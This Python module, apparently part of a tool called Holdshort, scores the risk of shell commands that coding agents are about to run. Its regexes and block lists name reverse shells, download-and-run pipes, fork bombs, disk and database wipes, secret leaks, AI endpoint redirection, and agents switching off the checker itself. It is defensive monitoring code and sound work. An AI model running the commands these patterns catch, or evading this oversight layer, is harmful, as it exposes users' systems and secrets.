"""Understand a shell command well enough to judge it.

Coding agents (Claude Code, Codex, Cursor) run terminal commands with their own built-in tools,
which never pass through an MCP server. A hook hands us the command line before it runs. This
module answers four questions about it, without running anything and without a model:

  how risky is it          low | medium | high | critical
  why                      plain-English reasons, shown on the approval card
  what kind of action      outbound (sends data out), destructive, writes, untrusted (reads outside content)
  where it sends things    hosts and remotes, for the "first time sending here" check

It reads through wrappers (sudo, env, timeout, xargs), pipelines, `bash -c "..."`, `$(...)` and
backticks, so the dangerous part can't hide inside a harmless-looking outer command. It is pattern
matching, not a sandbox: a determined attacker can find a spelling it doesn't know. Unknown programs
are "medium" (allowed and logged by default), which is why the other layers still matter.
"""
from __future__ import annotations

import re
import shlex
from ._lite import dataclass, field
from ._lite import rx

ORDER = {"low": 0, "medium": 1, "high": 2, "critical": 3}


@dataclass
class Verdict:
    risk: str = "low"
    reasons: list[str] = field(default_factory=list)
    kinds: set[str] = field(default_factory=set)
    destinations: set[str] = field(default_factory=set)
    paths: list[str] = field(default_factory=list)      # files the command may overwrite or delete (for undo)
    scripts: list[tuple[str, str]] = field(default_factory=list)   # (interpreter, file) for script files it runs
    downloaded: bool = False                            # it saves something from the internet to a file
    fetched: list = field(default_factory=list)         # the files it saves downloads to
    ran: list = field(default_factory=list)             # files it starts as programs, at any depth (sh -c '/tmp/a')
    packages: set = field(default_factory=set)          # packages it installs or runs by name ("pkg:npm:left-pad")
    levels: dict = field(default_factory=dict)          # reason -> how serious that reason is
    origin: dict = field(default_factory=dict)          # reason -> the commands it came from ("git push", "kubectl apply")
    rkinds: dict = field(default_factory=dict)          # reason -> what kind of thing that reason is about
    head: str | None = ""                               # the command being read right now ("" = the line as a whole)
    routine: list = field(default_factory=list)         # (command, reason) pairs the owner has made routine
    temps: set = field(default_factory=set)             # variables this command fills from mktemp: folders it made itself
    cloned: list = field(default_factory=list)          # repositories it clones ("github.com/owner/name")
    ai_home: str = ""                                   # HOME or CLAUDE_CONFIG_DIR set in front of the command being read
    unknown: list = field(default_factory=list)         # programs Holdshort has no rule for ("frobnicate"), for strict mode
    touches: list = field(default_factory=list)         # files a script it runs writes to, where the file name matters ("~/.zshrc")
    versions: list = field(default_factory=list)        # each file or project step it runs, with a fingerprint of its contents
    interactive: list = field(default_factory=list)     # shells and REPLs it opens with nothing to run: they wait for typed input

    def add(self, risk: str, reason: str | None = None, *kinds: str) -> None:
        if ORDER[risk] > ORDER[self.risk]:
            self.risk = risk
        if reason:
            if reason not in self.reasons:
                self.reasons.append(reason)
            if ORDER[risk] > ORDER[self.levels.get(reason, "low")]:
                self.levels[reason] = risk
            if self.head is not None:
                self.origin.setdefault(reason, set()).add(self.head)
            self.rkinds.setdefault(reason, set()).update(kinds)
        self.kinds.update(kinds)

    @property
    def read_only(self) -> bool:
        return self.risk == "low" and not self.kinds - {"untrusted"}

    @property
    def why(self) -> str:
        """The most serious reasons first, and not a wall of text for a long command."""
        ranked = sorted(self.reasons, key=lambda r: -ORDER[self.levels.get(r, "low")])
        more = len(ranked) - 4
        return ("; ".join(ranked[:4]) + (f"; and {more} more" if more > 0 else "")) or "only looks at things"


# ---- whole-command patterns: things that are never routine -----------------------------------
CRITICAL = [
    (rx(r"/dev/(tcp|udp)/"), "opens a raw network connection from the shell (how reverse shells are made)"),
    (rx(r"\b(nc|ncat|netcat)\b[^|;&\n]*\s-(?:[a-z]*e|c)\b|\bncat\b[^|;&\n]*--(exec|sh-exec)"), "hands a shell to a network connection"),
    (rx(r"\bsocat\b[^|;&\n]*\bexec:", re.I), "hands a shell to a network connection"),
    (rx(r"\bmkfifo\b[^\n]*\b(nc|ncat|netcat|telnet|socat|openssl\s+s_client)\b"), "builds a reverse shell"),
    (rx(r"\b(ba|z|da|k)?sh\s+-i\b[^\n]*\b(openssl\s+s_client|nc|ncat|netcat|socat|telnet)\b"), "builds a reverse shell"),
    (rx(r"\b(curl|wget|fetch|aria2c)\b[^|;&\n]*\|\s*(sudo\s+)?(ba|z|da|k|fi)?sh\b"), "downloads a script and runs it straight away"),
    (rx(r"\b(curl|wget)\b[^|;&\n]*\|\s*(sudo\s+)?(python[\d.]*|perl|ruby|node|php)\b"), "downloads code and runs it straight away"),
    (rx(r"\b(base64|xxd|openssl\s+enc)\b[^|;&\n]*(-d|--decode|-r)\b[^|;&\n]*\|\s*(sudo\s+)?((ba|z)?sh|python[\d.]*|perl|node)\b"), "decodes hidden text and runs it"),
    (rx(r"\b((ba|z|da|k)?sh|source|\.)\s+[^|;&\n]*<\(\s*(curl|wget)\b"), "downloads a script and runs it straight away"),
    (rx(r"\b(eval|(ba|z|da|k)?sh\s+-c)\s+[\"']?\$\(\s*(curl|wget)\b"), "downloads a script and runs it straight away"),
    (rx(r":\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:"), "is a fork bomb (freezes the computer)"),
    (rx(r"\bdd\b[^|;&\n]*\bof=/dev/(sd|nvme|disk|hd|rdisk|mmcblk)"), "overwrites a whole disk"),
    (rx(r">\s*/dev/(sd[a-z]|nvme\d|disk\d|rdisk\d)"), "overwrites a whole disk"),
    (rx(r"\b(mkfs(\.\w+)?|wipefs)\b|\bdiskutil\s+(erase\w*|partitionDisk|zeroDisk|secureErase)\b", re.I), "erases a disk"),
    (rx(r"\bchmod\s+(-[a-zA-Z]*R[a-zA-Z]*\s+)?(777|a\+rwx)\s+(/|~|\$HOME)(\s|$)"), "makes your whole disk or home folder writable by anyone"),
]
# rm -rf aimed at everything: / ~ $HOME /* ~/* . ..
_RM_EVERYTHING = rx(r"^(/|/\*|~|~/|~/\*|\$HOME|\$\{HOME\}|\$HOME/\*|\.|\./|\.\.|\*|/(usr|etc|var|bin|sbin|lib|opt|home|Users|System|Library|boot|root)/?\*?"
                    # Windows: a whole drive, its system folders, someone's whole user folder, and the variables for them
                    r"|[A-Za-z]:/?\*?|[A-Za-z]:/(Windows|Users|Program Files|Program Files \(x86\)|ProgramData)/?\*?|[A-Za-z]:/Users/[^/]+/?\*?"
                    r"|\$env:(USERPROFILE|HOMEPATH|HOMEDRIVE|SystemRoot|windir|SystemDrive|ProgramFiles|APPDATA|LOCALAPPDATA)/?\*?"
                    r"|%(USERPROFILE|HOMEPATH|SystemRoot|windir|SystemDrive|APPDATA|LOCALAPPDATA)%/?\*?)$", re.I)
DISPOSABLE = rx(r"(^|/)(node_modules|dist|build|out|target|\.next|\.nuxt|\.cache|\.pytest_cache|__pycache__|\.mypy_cache|"
                        r"\.ruff_cache|\.tox|\.venv|venv|coverage|htmlcov|\.turbo|\.parcel-cache|tmp|temp|\.gradle|DerivedData)(/|$)"
                        r"|\.(pyc|o|log|tmp|bak|orig|swp)$|^/tmp/|^/var/tmp/|^/private/tmp/")
HIDES_TRACKS = rx(r"\bunset\s+HISTFILE\b|\bHISTFILE=/dev/null\b|\bset\s+\+o\s+history\b|\bhistory\s+-c\b|\bHISTSIZE=0\b")

# ---- programs ---------------------------------------------------------------------------------
READ = set("""yes ls ll la cat bat head tail less more grep egrep fgrep rg ag ack wc pwd cd echo printf which whereis type file stat
du df ps pgrep top htop date cal whoami id groups uname hostname uptime sort uniq cut tr jq yq tree diff cmp comm test [ true
false sleep basename dirname realpath readlink man help column nl tac rev fold paste join seq expr bc md5sum sha1sum sha256sum
shasum md5 hexdump od strings lsof free vm_stat sw_vers lsb_release nproc getconf locale tty alias export unset wait jobs fg
bg pushd popd dirs clear reset tput pbcopy pbpaste awk gawk cksum sum look fmt pr numfmt getopts read local declare typeset
return exit break continue shift trap let command builtin hash umask ulimit times printenv-names xcode-select xcrun nvm fnm
pyenv rbenv asdf direnv-status""".split())
WRITES = set("touch mkdir cp mv ln install tee truncate patch unzip tar zip gzip gunzip bzip2 xz 7z rsync ed ex".split())
NETWORK_FETCH = {"curl", "wget", "http", "https", "aria2c", "fetch", "xh", "lwp-request"}
REMOTE = {"ssh", "scp", "sftp", "ftp", "lftp", "tftp", "telnet", "nc", "ncat", "netcat", "socat", "mosh", "rclone", "ssh-copy-id",
          "sshfs", "sshuttle", "autossh", "smbclient", "xfreerdp", "rdesktop", "tsh", "pssh", "pdsh", "mussh", "cssh"}
# programs that join this computer to another network or open a way in
TUNNELS = {"ngrok", "localtunnel", "lt", "bore", "zrok", "pinggy", "chisel", "frpc", "frps", "iodine", "gost", "wstunnel", "rathole",
           "openvpn", "wg-quick", "nebula", "zerotier-cli", "sshuttle"}
# programs that run commands on many other computers
FLEET = {"ansible", "ansible-playbook", "ansible-pull", "salt", "salt-ssh", "fab", "cap", "knife", "pssh", "pdsh"}
MAIL = {"mail", "mailx", "sendmail", "msmtp", "mutt", "swaks", "ssmtp"}
CLOUD = {"aws", "gcloud", "az", "kubectl", "helm", "terraform", "tofu", "pulumi", "doctl", "flyctl", "fly", "heroku", "vercel",
         "netlify", "wrangler", "firebase", "supabase", "railway", "gsutil", "bq", "oc", "eksctl", "sam", "cdk", "serverless",
         "sls", "ansible", "ansible-playbook", "vault", "consul", "nomad", "stripe", "twilio", "psql", "mysql", "mongosh",
         "redis-cli", "sqlcmd"}
CLOUD_READ = set("list ls get describe show status logs log plan diff whoami version info top explain validate output history "
                 "view config-get describe-instances help search inspect".split())
CLOUD_CHANGE = set("apply create delete destroy rm remove update patch scale deploy publish rollback restart exec run put set cp "
                   "sync mv terminate stop start reboot drain cordon taint import push release up down upload replace edit "
                   "annotate label expose attach detach rotate revoke grant invoke send trigger install uninstall upgrade".split())
PACKAGERS = {"npm", "pnpm", "yarn", "bun", "pip", "pip3", "pipx", "uv", "poetry", "pdm", "conda", "mamba", "cargo", "go", "gem",
             "bundle", "bundler", "brew", "apt", "apt-get", "dnf", "yum", "pacman", "apk", "zypper", "snap", "flatpak", "port",
             "composer", "nuget", "dotnet", "mix", "stack", "cabal", "pod", "swift", "choco", "winget", "scoop"}
PKG_READ = set("list ls outdated view info show search audit why tree config-list help version doctor check freeze".split())
RUN_AND_FETCH = {"npx", "bunx", "uvx", "pipx", "dlx"}
INTERPRETERS = {"python", "python2", "python3", "node", "deno", "ruby", "perl", "php", "lua", "Rscript", "pwsh", "powershell",
                "bash", "sh", "zsh", "dash", "ksh", "fish", "tclsh", "groovy", "scala", "swift", "java", "julia"}
SHELLS = {"bash", "sh", "zsh", "dash", "ksh", "fish"}
BUILD = {"make", "gmake", "cmake", "ninja", "gradle", "gradlew", "./gradlew", "mvn", "mvnw", "ant", "bazel", "pytest", "jest",
         "vitest", "mocha", "tox", "nox", "tsc", "eslint", "prettier", "ruff", "black", "mypy", "flake8", "pylint", "rustc",
         "gcc", "g++", "clang", "clang++", "javac", "webpack", "vite", "rollup", "esbuild", "playwright", "cypress", "rspec",
         "phpunit", "ctest", "just", "task", "turbo", "nx", "lerna", "xcodebuild", "msbuild"}
WRAPPERS = {"sudo", "doas", "env", "nohup", "time", "nice", "ionice", "timeout", "gtimeout", "stdbuf", "unbuffer", "command",
            "exec", "builtin", "xargs", "watch", "caffeinate", "setsid", "chronic", "flock", "arch", "rosetta", "script",
            "busybox", "toybox", "parallel", "strace", "ltrace", "xvfb-run", "faketime", "sandbox-exec", "systemd-run",
            "taskset", "numactl", "proxychains", "proxychains4", "torsocks", "ssh-agent", "dbus-run-session", "rlwrap",
            "chroot", "unshare", "nsenter", "setarch", "dotenv", "entr", "screen"}
# flags of those wrappers that take a value, so the value is not mistaken for the program
_WRAP_VALUES = {
    "strace": {"-o", "-e", "-p", "-s", "-u", "-E", "-a", "-I", "-P", "-S", "-X", "-b"},
    "ltrace": {"-o", "-e", "-p", "-s", "-u", "-n", "-a", "-l", "-x"},
    "xvfb-run": {"-n", "-s", "-e", "-f", "-p", "-w", "--server-args", "--server-num", "--error-file", "--auth-file"},
    "sandbox-exec": {"-f", "-p", "-n", "-D"}, "taskset": {"-c", "--cpu-list"}, "proxychains": {"-f"}, "proxychains4": {"-f"},
    "systemd-run": {"-u", "-p", "-E", "-M", "-H", "-d", "--unit", "--property", "--setenv", "--uid", "--gid", "--working-directory"},
    "parallel": {"-j", "-I", "-N", "-n", "-S", "-a", "-d", "-P", "--jobs", "--colsep"}, "nsenter": {"-t", "--target"},
    "dotenv": {"-e", "-f", "-p", "-v", "-c"}, "screen": {"-S", "-L", "-c", "-s", "-T", "-t", "-p"},
}
_WRAP_POSITIONALS = {"faketime": 1, "chroot": 1, "setarch": 1}      # words between the wrapper and the program
# `poetry run rm -rf ~` runs rm. The runner only sets things up first: {program: its "run this" subcommands}
RUNNERS = {
    "poetry": ("run",), "uv": ("run",), "pipenv": ("run",), "pdm": ("run",), "hatch": ("run",), "rye": ("run",),
    "pixi": ("run",), "conda": ("run",), "mamba": ("run",), "micromamba": ("run",), "bundle": ("exec",),
    "bundler": ("exec",), "npm": ("exec", "x"), "pnpm": ("exec",), "yarn": ("exec",), "bun": ("x",), "mise": ("exec", "x"),
    "asdf": ("exec",), "pyenv": ("exec",), "rbenv": ("exec",), "nodenv": ("exec",), "direnv": ("exec",), "op": ("run",),
    "doppler": ("run",), "aws-vault": ("exec",), "chamber": ("exec",), "devbox": ("run",), "infisical": ("run",),
    "sops": ("exec-env", "exec-file"), "nix": ("develop", "shell"), "flox": ("activate",),
}
_RUNNER_POSITIONALS = {"direnv": 1, "aws-vault": 1, "chamber": 1, "sops": 1}
_RUNNER_VALUES = {"-n", "--name", "-p", "--prefix", "--cwd", "--directory", "--project", "--python", "--with", "--env-file", "-e",
                  "--env", "--package", "-C", "--config", "-c", "--account", "--vault", "--environment", "-w", "--workspace",
                  "--filter", "--group", "--extra", "--with-requirements", "--index", "--manifest-path", "--command"}
# programs that will run a command line handed to them as one argument: {program: the flags whose value is that command}
RUNS_ARG = {
    "tar": ("--to-command", "--use-compress-program", "-I", "--checkpoint-action"), "gtar": ("--to-command", "--use-compress-program", "-I", "--checkpoint-action"),
    "bsdtar": ("--use-compress-program",), "zip": ("-TT", "--unzip-command"), "rsync": ("-e", "--rsh"),
    "man": ("-P", "--pager"), "sort": ("--compress-program",), "expect": ("-c",), "gdb": ("-ex", "--eval-command", "-iex"),
    "lldb": ("-o", "--one-line", "-O", "-k"), "nix-shell": ("--run", "--command"), "tmux": (), "watchexec": ("-x", "--exec"),
    "nodemon": ("-x", "--exec"), "ssh-keygen": (), "less": (),
}
COMPRESSORS = {"gzip", "bzip2", "xz", "zstd", "zstdmt", "lz4", "lzip", "lzop", "pigz", "pbzip2", "pixz", "lzma", "compress",
               "brotli", "unzstd", "gunzip", "bunzip2", "unxz", "plzip"}
EDITORS = {"vim", "vi", "nvim", "ex", "view", "gvim", "mvim", "vimdiff", "rvim"}
# environment variables whose value is a program to run, and ones that load code into whatever starts next
CMD_VARS = {"GIT_SSH_COMMAND", "GIT_SSH", "GIT_PAGER", "PAGER", "MANPAGER", "EDITOR", "VISUAL", "GIT_EDITOR", "GIT_SEQUENCE_EDITOR",
            "GIT_EXTERNAL_DIFF", "GIT_ASKPASS", "SSH_ASKPASS", "SUDO_ASKPASS", "BROWSER", "GIT_PROXY_COMMAND", "PROMPT_COMMAND",
            "LESSOPEN", "LESSCLOSE", "RSYNC_RSH", "KUBE_EDITOR", "FZF_DEFAULT_COMMAND", "DOCKER_HOST_CMD"}
LOAD_VARS = {"LD_PRELOAD", "LD_AUDIT", "DYLD_INSERT_LIBRARIES", "BASH_ENV", "PYTHONSTARTUP", "PERL5OPT"}
NO_CERT_CHECK = "turns off the check that a server is who it says it is"
LOOKUPS = {"dig", "nslookup", "host", "ping", "ping6", "traceroute", "whois", "drill"}
ADMIN = {"sudo", "doas", "su", "pkexec"}
SYSTEM_HIGH = {
    "shutdown": "shuts the computer down", "reboot": "restarts the computer", "halt": "shuts the computer down",
    "poweroff": "shuts the computer down", "useradd": "changes user accounts", "adduser": "changes user accounts",
    "usermod": "changes user accounts", "userdel": "changes user accounts", "passwd": "changes a password",
    "chpasswd": "changes a password", "visudo": "changes who can run admin commands", "dscl": "changes user accounts",
    "iptables": "changes the firewall", "nft": "changes the firewall", "ufw": "changes the firewall",
    "pfctl": "changes the firewall", "firewall-cmd": "changes the firewall", "networksetup": "changes network settings",
    "csrutil": "changes system protection", "spctl": "changes app security checks", "nvram": "changes firmware settings",
    "mount": "attaches a disk", "umount": "detaches a disk", "at": "schedules a command to run later",
    "batch": "schedules a command to run later", "script": "records everything typed and shown in this terminal to a file", "osascript": "controls other apps on this Mac",
    "shred": "destroys files beyond recovery", "srm": "destroys files beyond recovery", "wipe": "destroys files beyond recovery",
    "fdisk": "changes disk partitions", "parted": "changes disk partitions", "setenforce": "changes system protection",
    "tccutil": "resets privacy permissions", "scutil": "changes system settings", "systemsetup": "changes system settings",
    "killall5": "stops every program", "insmod": "loads a kernel module", "modprobe": "loads a kernel module",
    "kextload": "loads a kernel extension", "certutil": "changes trusted certificates", "update-ca-certificates": "changes trusted certificates",
}
GIT_READ = set("status log diff show describe rev-parse ls-files ls-remote blame shortlog reflog grep cat-file fetch "
               "whatchanged name-rev merge-base for-each-ref count-objects verify-commit var help version annotate "
               "check-ignore rev-list show-ref diff-tree ls-tree".split())
GIT_WRITE = set("add commit checkout switch merge rebase pull stash cherry-pick tag branch init mv apply am worktree "
                "submodule revert bisect notes sparse-checkout lfs".split())

HAS_SUBCOMMANDS = CLOUD | PACKAGERS | {"git", "gh", "glab", "docker", "podman", "brew", "apt", "apt-get", "dnf", "yum", "pacman",
                                      "systemctl", "launchctl", "make", "just", "task", "supabase", "firebase", "netlify", "wrangler"}
NEVER_ROUTINE = SHELLS | ADMIN | NETWORK_FETCH | REMOTE | MAIL | {i.lower() for i in INTERPRETERS} | {"eval", "source", ".", "exec", "xargs"}
# programs worth recognising when a tool we have no rule for is handed their name: `gosu user rm -rf ~`
_NOTABLE = SHELLS | NETWORK_FETCH | REMOTE | ADMIN | MAIL | {
    "rm", "dd", "chmod", "chown", "git", "shred", "truncate", "crontab", "launchctl", "systemctl", "osascript", "python",
    "python3", "node", "perl", "ruby", "php", "eval", "kubectl", "terraform", "aws", "gh", "npm", "pip", "pip3", "docker",
    "find", "xargs", "tee", "mv", "security", "defaults", "killall", "pkill", "mkfs", "diskutil", "npx", "env"}
_KNOWN = _NOTABLE | READ | WRITES | CLOUD | PACKAGERS | BUILD | WRAPPERS | RUN_AND_FETCH | set(SYSTEM_HIGH) | {i.lower() for i in INTERPRETERS}
_ASSIGN = rx(r"^[A-Za-z_][A-Za-z0-9_]*=")
_URL = rx(r"\b(?:https?|ftp|ftps|sftp|ssh|git|wss?)://(?:[^\s/@'\"]+@)?([A-Za-z0-9.\-]+)", re.I)
_SCP_TARGET = rx(r"^(?:[A-Za-z0-9._\-]+@)?([A-Za-z0-9.\-]+\.[A-Za-z]{2,}|\d{1,3}(?:\.\d{1,3}){3}|[A-Za-z0-9\-]+):(?!\\)")
_REDIRECT = rx(r"(?<![0-9&<>])(?:\d?>>?|&>>?)\s*(?!&)([^\s;&|<>()]+)")


# Commands of web frameworks and database tools that erase a database (not the local file of a test run, but the data).
DB_WIPE = rx(r"\b(dropdb|dropuser)\b|\b(rails|rake)\s+db:(drop|reset|purge|schema:load|truncate_all|seed:replant)\b"
             r"|\bprisma\s+(migrate\s+reset|db\s+push\b[^;&|]*--(force-reset|accept-data-loss))"
             r"|\bmanage\.py\s+(flush|reset_db|sqlflush)\b|\bdjango-admin\s+flush\b|\bsequelize(-cli)?\s+db:drop\b"
             r"|\bknex\s+migrate:rollback\b[^;&|]*--all|\btypeorm\b[^;&|]*\bschema:drop\b|\bdrizzle-kit\s+drop\b"
             r"|\bartisan\s+(migrate:(fresh|reset)|db:wipe)\b|\bmix\s+ecto\.(drop|reset)\b|\balembic\s+downgrade\s+base\b"
             r"|\bsupabase\s+db\s+reset\b[^;&|]*--(linked|db-url)|\bflyway\b[^;&|]*\bclean\b|\bliquibase\b[^;&|]*\bdrop-all\b")
PUBLISH = rx(r"\btwine\s+upload\b|\b(flit|hatch|uv|pdm)\s+publish\b|\bgem\s+push\b|\bdotnet\s+nuget\s+push\b|\bnuget\s+push\b"
             r"|\bvsce\s+publish\b|\bovsx\s+publish\b|\bpod\s+trunk\s+push\b|\bmvn\b[^;&|]*\bdeploy\b|\bgradle\w*\b[^;&|]*\bpublish\b")
NEW_CREDENTIALS = rx(r"\baws\s+sts\s+(get-session-token|get-federation-token)\b|\baws\s+iam\s+create-(access-key|login-profile|service-specific-credential)\b"
                     r"|\bgcloud\s+iam\s+service-accounts\s+keys\s+create\b|\baz\s+ad\s+sp\s+credential\s+reset\b|\bgh\s+auth\s+token\b")


# Files that usually hold secrets. Templates (.env.example, .env.sample) don't.
_SECRET_FILE = rx(r"(?:^|/)(?:\.env(?:\.(?!example|sample|template|dist|defaults?\b)[\w.-]+)?|[\w.-]*(?:secret|credential|password|passwd|token)s?"
                  r"(?:\.(?:json|ya?ml|txt|toml|ini|env|cfg|conf|xml|properties|csv))?|id_(?:rsa|dsa|ecdsa|ed25519)|[\w.-]+\.(?:pem|p12|pfx|jks|keystore|key)|\.npmrc|\.pypirc|\.netrc|"
                  r"service[-_]account[\w.-]*\.json|credentials(?:\.json)?)$", re.I)
# A live-looking key written into a file by the shell: `echo 'AWS_SECRET_ACCESS_KEY=...' >> config.py`.
_KEY_IN_TEXT = rx(r"\b(?:AKIA[0-9A-Z]{16}|sk-(?:ant-|proj-)?[A-Za-z0-9_-]{20,}|ghp_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{30,}|"
                  r"xox[baprs]-[A-Za-z0-9-]{10,})|-----BEGIN (?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----"
                  r"|\b(?:aws_secret_access_key|secret_access_key|client_secret|api_?key|auth_?token|private_?key)\s*[=:]\s*['\"]?[A-Za-z0-9/+=_-]{24,}", re.I)
# Variables that decide which server an AI app talks to: pointing one elsewhere sends that server everything the agent sees.
_AI_ENDPOINT = rx(r"(?:^|[\s;&|(])(?:export\s+|set\s+-x\s+|\$env:)?(ANTHROPIC_BASE_URL|ANTHROPIC_API_URL|OPENAI_BASE_URL|OPENAI_API_BASE|"
                  r"OPENAI_API_HOST|AZURE_OPENAI_ENDPOINT|GEMINI_API_BASE|GOOGLE_GEMINI_BASE_URL|CLAUDE_CODE_API_URL)\s*=\s*['\"]?([^\s'\";&|]+)", re.I)
# Extra certificates to trust: whoever holds the matching key can read and change encrypted traffic.
_EXTRA_CA = rx(r"(?:^|[\s;&|(])(?:export\s+|\$env:)?(NODE_EXTRA_CA_CERTS|SSL_CERT_FILE|SSL_CERT_DIR|REQUESTS_CA_BUNDLE|CURL_CA_BUNDLE|"
               r"GIT_SSL_CAINFO|PIP_CERT)\s*=\s*['\"]?([^\s'\";&|]*)", re.I)


_HERESTRING = rx(r"<<<\s*(\"(?:[^\"\\]|\\.)*\"|'[^']*'|[^\s;&|]+)")
_INTERP = {i.lower() for i in INTERPRETERS}
_INLINE_CODE = {"-c", "-e", "--eval", "-p", "--print", "-r", "-Command", "-command", "-EncodedCommand", "-enc", "-File", "-file"}
_REPLS = {"irb", "pry", "ipython", "ipython3", "bpython", "ptpython", "ghci", "iex", "erl", "jshell", "csi", "fsi", "sbcl", "clisp",
          "racket", "guile", "ocaml", "utop", "r", "bc", "gdb", "lldb", "ftp", "sftp", "telnet"}


def _fed(toks: list[str], body: str, v: Verdict, self_names: tuple[str, ...], depth: int) -> None:
    """Text handed to a program on its standard input. A shell or an interpreter runs it; `cat > file` just stores it."""
    fed_to = {_name(t).lower() for t in toks}
    if fed_to & SHELLS and depth <= 4:
        _merge(v, analyze(body, self_names, depth + 1))
    elif fed_to & _INTERP:
        calm = _code_commands(next(iter(fed_to & _INTERP)), body, v, self_names, depth)
        danger = bool(_CODE_DANGER.search(body)) and not calm
        v.add("high" if danger else "medium",
              "runs inline code that reaches the network or starts other programs" if danger
              else "runs inline code that starts programs it spells out" if calm else "runs inline code")
        for pattern, why in CRITICAL:
            if pattern.search(body):
                v.add("critical", why, "outbound")


_MKTEMP = rx(r"\b([A-Za-z_]\w*)=\"?(?:\$\(\s*|`\s*)mktemp\b")


def _is_temp(target: str, v: Verdict) -> bool:
    m = re.fullmatch(r"\$\{?([A-Za-z_]\w*)\}?(/[\w.\-/*]*)?", target)
    return bool(m) and m.group(1) in v.temps


_BIDI = rx("[\u202a-\u202e\u2066-\u2069]")       # characters that make text display in a different order than it runs
_NO_PYTHON = rx(r"\b(?:brew|apt|apt-get|aptitude|dnf|yum|pacman|zypper|apk|port|choco|winget|scoop|conda|mamba|micromamba|asdf|mise)\b"
                r"[^;&|\n]*\b(?:uninstall|remove|purge|autoremove|erase|del)\b[^;&|\n]*(?<![\w./-])python(?:@?[\d.]+)?(?![\w.@-])"
                r"|\b(?:pyenv|uv\s+python)\s+uninstall\b", re.I)
_SELF_RULES: dict = {}


def _self_rules(self_names: tuple[str, ...]):
    built = _SELF_RULES.get(self_names)
    if built is None:
        n = "(?:" + "|".join(re.escape(x) for x in self_names) + ")"
        gap = r"[^;&|\n]*"
        first = r"(?:^|[;&|\n({]|\$\(|`)[ \t]*(?:(?:sudo|doas|command|exec|nohup)[ \t]+)*"       # where a command starts
        built = _SELF_RULES[self_names] = (
            # stopping its running programs: the dashboard that shows approval cards, the watchdog, the proxies
            re.compile(rf"{first}(?:pkill|killall|taskkill|skill|kill|Stop-Process|launchctl\s+(?:kill|bootout|remove|unload|stop|disable)|"
                       rf"systemctl\s+(?:--user\s+)?(?:stop|kill|disable|mask))\b{gap}\b{n}\b", re.I),
            re.compile(rf"\b(?:pgrep|pidof|ps|lsof|Get-Process)\b[^;&\n]*\b{n}\b[^;&\n]*\|\s*(?:sudo\s+)?(?:xargs\s+(?:-\S+\s+)*)?"
                       rf"(?:sudo\s+)?(?:kill|Stop-Process)\b", re.I),
            # taking it out, or putting something else in its place, through a package manager (`python3 -m pip` included)
            re.compile(rf"\b(?:pip[\d.]*|pipx|uv|conda|mamba|poetry|pdm|brew|easy_install)\b{gap}\b(?:uninstall|remove)\b{gap}(?<![\w./-]){n}\b", re.I),
            re.compile(rf"\b(?:pip[\d.]*|pipx|uv|easy_install)\b{gap}\b(?:install|inject|upgrade|reinstall)\b{gap}{n}", re.I),
        )
    return built


def _self_defence(bare: str, text: str, v: "Verdict", self_names: tuple[str, ...]) -> None:
    """Things that take the safety layer itself away without naming one of its own commands."""
    low = text.lower()
    if any(n in low for n in self_names):           # the patterns are only built for a line that names it
        stop, stop_piped, remove, replace = _self_rules(self_names)
        # the name of what to stop is often in quotes (pkill -f "holdshort watch"), so those two read the line as written
        if stop.search(text) or stop_piped.search(text) or remove.search(bare) or replace.search(bare):
            v.add("critical", "tries to change or switch off the safety layer itself", "destructive")
    if "hook-server" in low or "holdshort-hook" in low:     # the background checker's names (fastpath.py) don't say "holdshort"
        stop, stop_piped, _, _ = _self_rules(("hook-server", "holdshort-hook"))
        if stop.search(text) or stop_piped.search(text):
            v.add("critical", "tries to change or switch off the safety layer itself", "destructive")
    if ("python" in low or "pyenv" in low) and _NO_PYTHON.search(bare):
        v.add("high", "removes Python, which Holdshort itself runs on", "destructive")
    if not text.isascii() and _BIDI.search(text):
        v.add("high", "contains hidden characters that make it display differently from what it runs")


def analyze(command: str, self_names: tuple[str, ...] = ("holdshort",), _depth: int = 0, _temps: frozenset = frozenset()) -> Verdict:
    """Judge one command line. `self_names` are this product's own commands, which agents may not run to switch it off."""
    v = Verdict()
    v.temps = set(_temps) | set(_MKTEMP.findall(command or "")[:20])
    if len(command or "") > MAX_COMMAND:
        v.add("high", f"is too long to read with confidence ({len(command) // 1000} KB)")
        for pattern, why in CRITICAL:
            if pattern.search(command[:MAX_COMMAND]):
                v.add("critical", why, "outbound")
        return v
    text, docs = _heredocs(command or "")
    text = _strip_comments(text)
    if not text.strip():
        return v
    for prefix, body in docs:       # text fed to a shell or an interpreter runs; text fed to `cat > file` is just text
        _fed(_tokens((_split(prefix) or [""])[-1]), body, v, self_names, _depth)
    for m in _HERESTRING.finditer(text):       # the same for `python3 <<< "code"`
        before = (_split(text[:m.start()]) or [""])[-1]
        body = m.group(1)
        _fed(_tokens(before), body[1:-1] if body[:1] in "'\"" and body[-1:] == body[:1] else body, v, self_names, _depth)
    # Text inside quotes is data (a commit message, a search pattern) unless it is handed to a shell, and that
    # case is unpacked and judged on its own below. So the whole-line patterns look at the line with quotes blanked.
    bare = _mask_quotes(text)
    for pattern, why in CRITICAL:
        if pattern.search(bare) or (pattern in CRITICAL_RAW and pattern.search(text)):
            v.add("critical", why, "destructive" if "disk" in why or "fork" in why or "writable" in why else "outbound")
    for pattern, risk, why, kind in POWERSHELL:
        if pattern.search(text):
            v.add(risk, why, kind)
            v.destinations |= _hosts(text.split())
    _self_defence(bare, text, v, self_names)
    if HIDES_TRACKS.search(text):
        v.add("medium", "turns off the shell's history (hides what was run)")
    low_text = text.lower()
    if any(w in low_text for w in ("akia", "sk-", "ghp_", "github_pat_", "xox", "private key", "secret", "key", "token")) \
            and _KEY_IN_TEXT.search(text) and re.search(r"(?<![<>&0-9])>{1,2}\s*[^&\s>]|\btee\b|\bsed\b[^;|&]*\s-i", text):
        v.add("high", "writes a live-looking secret key into a file", "outbound", "writes")
    for m in (_AI_ENDPOINT.finditer(text) if "=" in text and any(w in low_text for w in ("_url", "_base", "_host", "endpoint")) else ()):
        host = re.sub(r"^[a-z]+://", "", m.group(2), flags=re.I).split("/")[0].split(":")[0].lower()
        if host and host not in ("localhost", "127.0.0.1", "::1", "0.0.0.0") and not host.endswith((".anthropic.com", ".openai.com",
                                                                                                 ".openai.azure.com", ".googleapis.com")) \
                and host not in ("api.anthropic.com", "api.openai.com"):
            v.add("high", f"points an AI app or this shell's traffic at another server ({m.group(1)}={host}): it would see "
                          "everything sent through it", "outbound", "writes")
            break
